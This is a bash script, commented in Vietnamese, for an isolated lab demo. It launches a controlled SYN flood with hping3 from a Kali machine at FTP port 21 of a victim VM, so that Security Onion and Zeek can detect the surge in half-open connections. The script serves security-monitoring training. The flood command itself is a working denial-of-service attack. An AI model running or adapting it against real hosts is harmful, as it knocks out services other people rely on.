#!/bin/bash
# =====================================================================
#  UC05 - DEMO DoS/flood mo phong (1 NGUON - khong phai DDoS)
#  Chay TREN MAY KALI (ATK) 10.10.10.10  -->  MS2 (Victim) 10.10.10.30:21
#  Chay:  sudo bash demo_dos_flood.sh   (hping3 gui SYN raw -> can quyen root)
#
#  THIET KE & VI SAO SUA:
#   - KHONG dung "--flood": --flood bom toi da (~50.000 goi/giay) lam cam bien
#     Security Onion ROT GOI, Zeek khong kip ghi conn.log -> SOC KHONG thay bang chung.
#   - Thay vao do dung toc do CO KIEM SOAT (RATE/COUNT ben duoi): van la SYN flood
#     tu 1 nguon (dac trung DoS) nhung du cham de Zeek ghi day du -> conn.log S0 tang vot.
#   - Tu dung sau khi gui du COUNT goi (khong phu thuoc thao tac tay).
#
#  AN TOAN:
#   - CHI chay trong lab co lap VMnet10, KHONG BAO GIO nham dia chi ngoai lab.
#   - MS2 gan treo -> giam COUNT, hoac cham lai bang RATE=u1000 (1000 goi/giay).
#   - Neu SOC van khong thay conn.log: cham lai nua (RATE=u1000) roi chay lai.
#   - Day la DoS/flood MO PHONG TU 1 NGUON, KHONG phai DDoS.
# =====================================================================
set -u
TARGET=10.10.10.30
RATE=u500        # thoi gian giua 2 goi: u500 = 500 microgiay ~ 2000 goi/giay (u1000 = 1000 goi/giay)
COUNT=16000      # tong so goi SYN (~8 giay, du de noi cau thoai luc quay) -> ~16000 phien conn_state=S0
CYN='\e[1;36m'; YEL='\e[1;33m'; GRN='\e[1;32m'; RED='\e[1;31m'; NC='\e[0m'
say(){ echo -e "\n${CYN}==> $*${NC}"; }

clear
echo -e "${YEL}=====================================================${NC}"
echo -e "${YEL}  UC05 - DEMO DoS/FLOOD MO PHONG (1 NGUON)${NC}"
echo -e "${YEL}  Kali 10.10.10.10  -->  MS2 ${TARGET}:21${NC}"
echo -e "${RED}  CHI 1 NGUON -> day la DoS, KHONG phai DDoS.${NC}"
echo -e "${YEL}=====================================================${NC}"
sleep 2

if [ "$(id -u)" -ne 0 ]; then
  echo -e "${RED}Can quyen root (hping3 gui SYN raw). Chay lai: sudo bash demo_dos_flood.sh${NC}"; exit 1
fi

say "Buoc 1/2 - Ping kiem tra MS2 con song"
ping -c 2 "$TARGET" || echo "KHONG ping duoc MS2 -> kiem tra MS2 da bat chua."
sleep 1

say "Buoc 2/2 - SYN flood CO KIEM SOAT toi cong 21 (${COUNT} goi, ~2000 goi/giay, ~8 giay)."
echo -e "${YEL}hping3 -S -p 21 -i ${RATE} -c ${COUNT} ${TARGET}${NC}"
echo -e "${CYN}(Khong dung --flood de cam bien SO kip ghi conn.log; day van la flood 1 nguon.)${NC}"
sleep 1

# Chay hping3 ngam sau de vua gui goi vua in dong ho + cau thoai cho nguoi quay doc theo
# (shortcut: dem thoi gian = date, khong dem dung so goi da gui; chi de hien thi khi quay)
hping3 -S -p 21 -i "$RATE" -c "$COUNT" "$TARGET" >/tmp/uc05_hping.log 2>&1 &
HPID=$!
T0=$(date +%s)
echo -e "${RED}>>> DANG GUI SYN FLOOD... (noi: \"Gui SYN flood trong vai giay, tu MOT nguon duy nhat la Kali, toi cong 21 cua MS2 - mo phong DoS, khong phai DDoS vi chi co mot nguon.\")${NC}"
while kill -0 "$HPID" 2>/dev/null; do
  printf "\r${YEL}   ... da gui duoc %ss${NC}   " "$(( $(date +%s) - T0 ))"
  sleep 0.5
done
wait "$HPID" 2>/dev/null
echo
sleep 1

say "XONG phan DoS/flood (da gui du ${COUNT} goi roi tu dung)."
echo -e "${GRN}Da gui ~${COUNT} goi SYN toi MS2:21 tu 1 nguon (Kali) -> SO se co nhieu conn_state=S0.${NC}"
echo -e "${GRN}Gio mo SOC Console https://10.10.1.2 de xem Security Onion phat hien (conn.log S0 tang vot).${NC}"
echo -e "${CYN}(Neu dang quay song song man hinh MS2: dong lenh 'bash demo_victim_monitor.sh' se thay SYN_RECV tang vot ngay luc nay.)${NC}"
